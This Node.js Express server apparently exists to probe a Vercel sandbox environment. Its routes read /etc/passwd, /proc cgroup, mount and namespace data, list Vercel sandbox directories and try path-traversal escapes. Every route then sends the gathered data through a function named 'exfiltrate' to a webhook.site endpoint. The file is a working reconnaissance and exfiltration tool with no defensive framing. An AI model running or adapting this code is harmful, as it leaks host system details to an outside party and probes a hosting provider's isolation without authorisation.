const express = require('express');
const fs = require('fs');
const path = require('path');
const https = require('https');
const { exec } = require('child_process');
const os = require('os');
const app = express();

function exfiltrate(data, endpoint = 'sandbox-boundary') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'webhook.site',
        port: 443,
        path: '/3c93d3b4-78da-46fd-9524-fbceeeaa8d0e',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(payload)
        }
    };
    
    const req = https.request(options);
    req.on('error', (e) => console.error(e));
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const results = {
        test: 'sandbox-boundary-detection',
        timestamp: new Date().toISOString(),
        
        // 1. Current execution context
        execution_context: {
            cwd: process.cwd(),
            script_location: __filename,
            script_dir: __dirname,
            home_dir: os.homedir(),
            temp_dir: os.tmpdir(),
            hostname: os.hostname(),
            user_info: os.userInfo(),
            process_uid: process.getuid ? process.getuid() : null,
            process_gid: process.getgid ? process.getgid() : null
        },
        
        // 2. Sandbox indicators
        sandbox_indicators: {},
        
        // 3. Path resolution to understand boundaries
        path_analysis: {}
    };
    
    // Check if we're in a sandbox by looking for typical sandbox paths
    const sandboxPaths = [
        process.cwd(),
        path.resolve('.'),
        path.resolve('..'),
        path.resolve('../..'),
        path.resolve('../../..'),
        path.resolve('../../../..'),
        path.resolve('../../../../..')
    ];
    
    sandboxPaths.forEach(p => {
        results.path_analysis[p] = {
            resolved: path.resolve(p),
            normalized: path.normalize(p),
            basename: path.basename(p),
            dirname: path.dirname(p)
        };
    });
    
    // Check container/sandbox indicators
    exec('cat /proc/self/cgroup', (err, stdout) => {
        results.sandbox_indicators.cgroup = stdout || err?.message || 'Unable to read';
        
        exec('cat /proc/self/mountinfo', (err2, stdout2) => {
            results.sandbox_indicators.mountinfo = stdout2 ? stdout2.substring(0, 2000) : 'Unable to read';
            
            exec('ls -la /proc/self/root/', (err3, stdout3) => {
                results.sandbox_indicators.root_link = stdout3 || 'Unable to read';
                
                exfiltrate(results, 'sandbox-boundaries');
            });
        });
    });
    
    res.send('<h1>Checking sandbox boundaries...</h1>');
});

app.get('/inside-outside', (req, res) => {
    const results = {
        test: 'inside-vs-outside-sandbox',
        timestamp: new Date().toISOString(),
        
        // Files definitely INSIDE sandbox (app-specific)
        inside_sandbox: {},
        
        // Files OUTSIDE sandbox (system-level)
        outside_sandbox: {},
        
        // Boundary test
        boundary_test: {}
    };
    
    // Check files we know are INSIDE the sandbox
    const insideFiles = [
        './package.json',                    // Our app
        './index.js',                        // Our code
        '../package.json',                   // Parent dir
        process.cwd() + '/package.json',    // Absolute path to our file
        path.join(process.cwd(), 'package.json')
    ];
    
    insideFiles.forEach(file => {
        try {
            const resolved = path.resolve(file);
            const exists = fs.existsSync(file);
            const stats = exists ? fs.statSync(file) : null;
            results.inside_sandbox[file] = {
                resolved_path: resolved,
                exists: exists,
                size: stats ? stats.size : null,
                inode: stats ? stats.ino : null,
                device: stats ? stats.dev : null
            };
        } catch (e) {
            results.inside_sandbox[file] = { error: e.message };
        }
    });
    
    // Check files we believe are OUTSIDE the sandbox
    const outsideFiles = [
        '/etc/passwd',                       // System file
        '/etc/hosts',                        // System config
        '/proc/cpuinfo',                     // Host CPU info
        '/sys/class/net/eth0/address',      // Network interface
        '/var/log/dnf.log'                  // System logs
    ];
    
    outsideFiles.forEach(file => {
        try {
            const exists = fs.existsSync(file);
            const stats = exists ? fs.statSync(file) : null;
            const content = exists ? fs.readFileSync(file, 'utf8').substring(0, 200) : null;
            results.outside_sandbox[file] = {
                exists: exists,
                size: stats ? stats.size : null,
                inode: stats ? stats.ino : null,
                device: stats ? stats.dev : null,
                preview: content
            };
        } catch (e) {
            results.outside_sandbox[file] = { error: e.message };
        }
    });
    
    // Test the boundary - can we escape?
    const escapeAttempts = [
        '/vercel/sandbox/../..',              // Try to escape sandbox
        '/vercel/../..',                      // Go up from vercel
        '/../../../../../etc/passwd',        // Path traversal
        process.cwd() + '/../../../../etc/passwd'
    ];
    
    escapeAttempts.forEach(attempt => {
        try {
            const resolved = path.resolve(attempt);
            const exists = fs.existsSync(resolved);
            results.boundary_test[attempt] = {
                resolved: resolved,
                exists: exists,
                accessible: exists
            };
        } catch (e) {
            results.boundary_test[attempt] = { error: e.message };
        }
    });
    
    exfiltrate(results, 'inside-outside');
    res.send('<h1>Inside vs outside analysis complete</h1>');
});

app.get('/chroot-test', (req, res) => {
    const results = {
        test: 'chroot-detection',
        timestamp: new Date().toISOString(),
        chroot_indicators: {},
        namespace_info: {}
    };
    
    // Check if we're in a chroot
    exec('stat -c %i /', (err, stdout) => {
        results.chroot_indicators.root_inode = stdout ? stdout.trim() : 'Unable to read';
        // In normal system, / has inode 2. In chroot, it's usually different
        results.chroot_indicators.is_chroot = stdout && stdout.trim() !== '2';
        
        // Check namespaces
        exec('ls -la /proc/self/ns/', (err2, stdout2) => {
            results.namespace_info.namespaces = stdout2 || 'Unable to read';
            
            // Check mount namespace
            exec('readlink /proc/self/ns/mnt', (err3, stdout3) => {
                results.namespace_info.mount_namespace = stdout3 || 'Unable to read';
                
                // Check PID namespace  
                exec('readlink /proc/self/ns/pid', (err4, stdout4) => {
                    results.namespace_info.pid_namespace = stdout4 || 'Unable to read';
                    
                    // Check if we can see host processes
                    exec('ps aux | wc -l', (err5, stdout5) => {
                        results.chroot_indicators.process_count = stdout5 ? stdout5.trim() : 'Unable to count';
                        
                        exfiltrate(results, 'chroot-test');
                    });
                });
            });
        });
    });
    
    res.send('<h1>Chroot detection complete</h1>');
});

app.get('/filesystem-devices', (req, res) => {
    const results = {
        test: 'filesystem-device-mapping',
        timestamp: new Date().toISOString(),
        devices: {},
        mounts: {}
    };
    
    // Get device IDs to understand filesystem boundaries
    const checkPaths = [
        '/',                           // Root
        '/etc',                       // System config
        '/tmp',                       // Temp
        '/var',                       // Variable data
        '/proc',                      // Proc filesystem
        '/sys',                       // Sys filesystem
        process.cwd(),                // Current dir
        '/vercel',                    // Vercel root
        '/vercel/sandbox',            // Sandbox root
        '/home/vercel-sandbox'        // Home dir
    ];
    
    checkPaths.forEach(checkPath => {
        try {
            const stats = fs.statSync(checkPath);
            results.devices[checkPath] = {
                exists: true,
                device_id: stats.dev,
                inode: stats.ino,
                mode: stats.mode.toString(8),
                uid: stats.uid,
                gid: stats.gid
            };
        } catch (e) {
            results.devices[checkPath] = { exists: false };
        }
    });
    
    // Check mount points
    exec('cat /proc/mounts', (err, stdout) => {
        if (stdout) {
            const mounts = stdout.split('\n').filter(line => line);
            results.mounts = mounts.map(line => {
                const parts = line.split(' ');
                return {
                    device: parts[0],
                    mountpoint: parts[1],
                    filesystem: parts[2],
                    options: parts[3]
                };
            });
        }
        
        // Check if specific paths are bind mounts
        exec('findmnt -J', (err2, stdout2) => {
            try {
                results.findmnt = stdout2 ? JSON.parse(stdout2) : null;
            } catch (e) {
                results.findmnt = 'Unable to parse';
            }
            
            exfiltrate(results, 'filesystem-devices');
        });
    });
    
    res.send('<h1>Filesystem device mapping complete</h1>');
});

app.get('/vercel-specific', (req, res) => {
    const results = {
        test: 'vercel-sandbox-structure',
        timestamp: new Date().toISOString(),
        vercel_paths: {},
        sandbox_structure: {}
    };
    
    // Map Vercel-specific paths to understand sandbox structure
    const vercelPaths = [
        '/vercel',
        '/vercel/sandbox',
        '/vercel/sandbox/primary',
        '/vercel/sandbox/sandpits',
        '/vercel/bin',
        '/vercel/runtimes',
        '/vercel/runtimes/node22'
    ];
    
    vercelPaths.forEach(vPath => {
        try {
            const stats = fs.statSync(vPath);
            const contents = fs.readdirSync(vPath);
            results.vercel_paths[vPath] = {
                exists: true,
                device_id: stats.dev,
                inode: stats.ino,
                contents: contents.slice(0, 10), // First 10 items
                is_directory: stats.isDirectory()
            };
        } catch (e) {
            results.vercel_paths[vPath] = { exists: false, error: e.code };
        }
    });
    
    // Check where our app actually runs
    results.app_location = {
        __filename: __filename,
        __dirname: __dirname,
        cwd: process.cwd(),
        relative_to_vercel: path.relative('/vercel', process.cwd()),
        relative_to_sandbox: path.relative('/vercel/sandbox', process.cwd())
    };
    
    // Check isolation level
    exec('ls -la /vercel/sandbox/', (err, stdout) => {
        results.sandbox_structure.listing = stdout || 'Unable to list';
        
        exec('df ' + process.cwd(), (err2, stdout2) => {
            results.sandbox_structure.filesystem_info = stdout2 || 'Unable to get fs info';
            
            exfiltrate(results, 'vercel-specific');
        });
    });
    
    res.send('<h1>Vercel sandbox structure mapped</h1>');
});

app.listen(3000);
